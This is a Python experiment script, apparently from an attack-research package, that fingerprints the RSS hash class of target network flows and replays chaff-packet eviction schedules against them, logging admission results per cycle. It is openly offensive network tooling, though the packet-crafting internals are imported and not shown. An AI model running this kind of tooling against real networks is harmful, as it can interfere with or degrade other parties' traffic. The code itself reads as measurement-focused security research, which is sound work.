#!/usr/bin/env python3
"""Fingerprint the RSS class of other target flows and replay the matching class schedule."""

import argparse
import json
import random
import sys
from pathlib import Path
from types import SimpleNamespace

from no_key_attack.model_learning import observed_call
from no_key_attack.network_oracle import ChaffTuple, NetworkOracle, failure_message
from no_key_attack.oracle_profile import (
    add_profile_options,
    resolve_oracle_settings,
    settings_document,
)
from no_key_attack.replay_schedule import replay_cycles
from no_key_attack.rss_class_model import make_schedules


def parser():
    cli = argparse.ArgumentParser(description=__doc__)
    cli.add_argument("--model", type=Path, required=True)
    cli.add_argument("--output", type=Path, required=True)
    cli.add_argument("--target-port", type=int, action="append", required=True)
    cli.add_argument("--keys", type=int, help="fresh sources per class (default: as the model)")
    cli.add_argument("--minimal-result", type=Path, help="replay the minimal class set size")
    cli.add_argument("--extra-keys", type=int, default=2, help="sources added to the minimal set")
    cli.add_argument("--screen-blocks", type=int, default=5)
    cli.add_argument("--cycles", type=int, default=1000)
    cli.add_argument("--seed", type=int, default=1)
    cli.add_argument("--interface")
    cli.add_argument("--flush-network")
    cli.add_argument("--flush-keys", type=int)
    add_profile_options(cli)
    return cli


def validate_arguments(args):
    if (args.keys is not None and args.keys < 1) or args.screen_blocks < 1 or args.cycles < 1:
        raise ValueError("keys, screen blocks and cycles must be positive")
    if args.extra_keys < 0:
        raise ValueError("extra key count must not be negative")
    if any(not 1 <= port <= 65535 for port in args.target_port):
        raise ValueError("target ports must be in 1..65535")
    if len(set(args.target_port)) != len(args.target_port):
        raise ValueError("target ports must be distinct")
    if args.output.exists():
        raise ValueError("output path already exists")


def load_model(path):
    model = json.loads(path.read_text(encoding="utf-8"))
    if model.get("validation_status") != "admission_oracle_validated":
        raise ValueError("class model is not admission-validated")

    for field in ("parity_masks", "source_network", "destination_port", "holdout_sources"):
        if field not in model:
            raise ValueError(f"class model lacks {field}")
    return model


def replay_size(path, extra_keys, keys):
    """Return the measured minimal set size plus the margin or None for the full class set."""
    if path is None:
        return None

    minimal = json.loads(path.read_text(encoding="utf-8"))
    if minimal.get("status") != "complete" or not minimal.get("minimal_size"):
        raise ValueError("minimal class set result is incomplete")
    size = minimal["minimal_size"] + extra_keys
    if size > keys:
        raise ValueError("minimal set and margin exceed the class sources")
    return size


def class_flows(model, keys, seed):
    """Build one fresh-source eviction set per class, avoiding the model's holdout sources."""
    _, schedules = make_schedules(
        model["source_network"],
        tuple(model["parity_masks"]),
        set(model["holdout_sources"]),
        keys,
        1,
        seed,
        model["destination_port"],
    )
    return {index: [ChaffTuple(**row) for row in rows] for index, rows in schedules.items()}


def fingerprint(oracle, flows, blocks, seed):
    """Return the only class that admits the target in every block, or None."""
    rng = random.Random(f"class-transfer:{seed}:{oracle.settings.source_port}")
    classes = range(len(flows))
    rows = []

    for block in range(blocks):
        order = list(classes)
        rng.shuffle(order)
        outcomes = {}
        for index in order:
            label = f"fingerprint-{block + 1}-class-{index}"
            outcomes[index] = bool(observed_call(oracle, oracle.trial, flows[index], label))
        rows.append([outcomes[index] for index in classes])

    always = [index for index in classes if all(row[index] for row in rows)]
    never = [index for index in classes if not any(row[index] for row in rows)]
    unique = len(always) == 1 and len(never) == len(classes) - 1
    return (always[0] if unique else None), rows


def transfer_port(settings, flows, args, record):
    oracle = NetworkOracle(settings)

    try:
        target_class, rows = fingerprint(oracle, flows, args.screen_blocks, args.seed)
        record["target_class"] = target_class
        record["fingerprint"] = rows
        if target_class is None:
            return

        replayed = flows[target_class][: args.replay_keys]
        repeats = settings.chaff_packets_per_key
        sequence = [flow for flow in replayed for _ in range(repeats)]
        run = {"requested_cycles": args.cycles, "admissions": [], "cycle_elapsed_ms": []}
        replay_cycles(oracle, sequence, run, stop_on_miss=False)
        record["unique_sources"] = len(replayed)
        record["chaff_packets_per_cycle"] = len(sequence)
        record["executed_cycles"] = len(run["admissions"])
        record["admitted"] = sum(run["admissions"])
        record["missed_cycles"] = [
            number for number, admitted in enumerate(run["admissions"], 1) if not admitted
        ]
        record["admissions"] = run["admissions"]
        record["cycle_elapsed_ms"] = run["cycle_elapsed_ms"]
    finally:
        record["packets_sent"] = oracle.sent_packets
        oracle.close()


def write_result(path, result):
    with path.open("x", encoding="utf-8") as target:
        json.dump(result, target, indent=2)
        target.write("\n")


def main(argv=None):
    cli = parser()
    args = cli.parse_args(argv)

    try:
        validate_arguments(args)
        model = load_model(args.model)
        if args.keys is None:
            args.keys = len(model["holdout_sources"])
        args.replay_keys = replay_size(args.minimal_result, args.extra_keys, args.keys)
        flows = class_flows(model, args.keys, args.seed)
        settings = resolve_oracle_settings(args, defaults={"seed": args.seed})
    except (OSError, ValueError, KeyError, json.JSONDecodeError) as error:
        cli.error(str(error))

    result = {
        "schema_version": 1,
        "method": "class-model-target-transfer",
        "model": str(args.model),
        "model_active_class": model.get("active_class"),
        "model_target_port": settings.source_port,
        "oracle_settings": settings_document(settings),
        "keys_per_class": args.keys,
        "minimal_result": str(args.minimal_result) if args.minimal_result else None,
        "replay_keys": args.replay_keys or args.keys,
        "class_sets": {
            index: [flow.source for flow in class_set] for index, class_set in flows.items()
        },
        "targets": [],
        "status": "running",
        "error": None,
    }

    try:
        for port in args.target_port:
            record = {"target_port": port, "target_class": None}
            result["targets"].append(record)
            port_settings = SimpleNamespace(**{**vars(settings), "source_port": port})
            transfer_port(port_settings, flows, args, record)
            print(
                f"target port {port}: class {record['target_class']}, "
                f"{record.get('admitted', 0)}/{record.get('executed_cycles', 0)} admitted",
                flush=True,
            )
        result["status"] = "complete"
    except Exception as error:
        result["status"] = "failed"
        result["error"] = failure_message(error)
        print(f"class transfer failed: {result['error']}", file=sys.stderr, flush=True)
    finally:
        write_result(args.output, result)

    return 0 if result["status"] == "complete" else 1


if __name__ == "__main__":
    raise SystemExit(main())
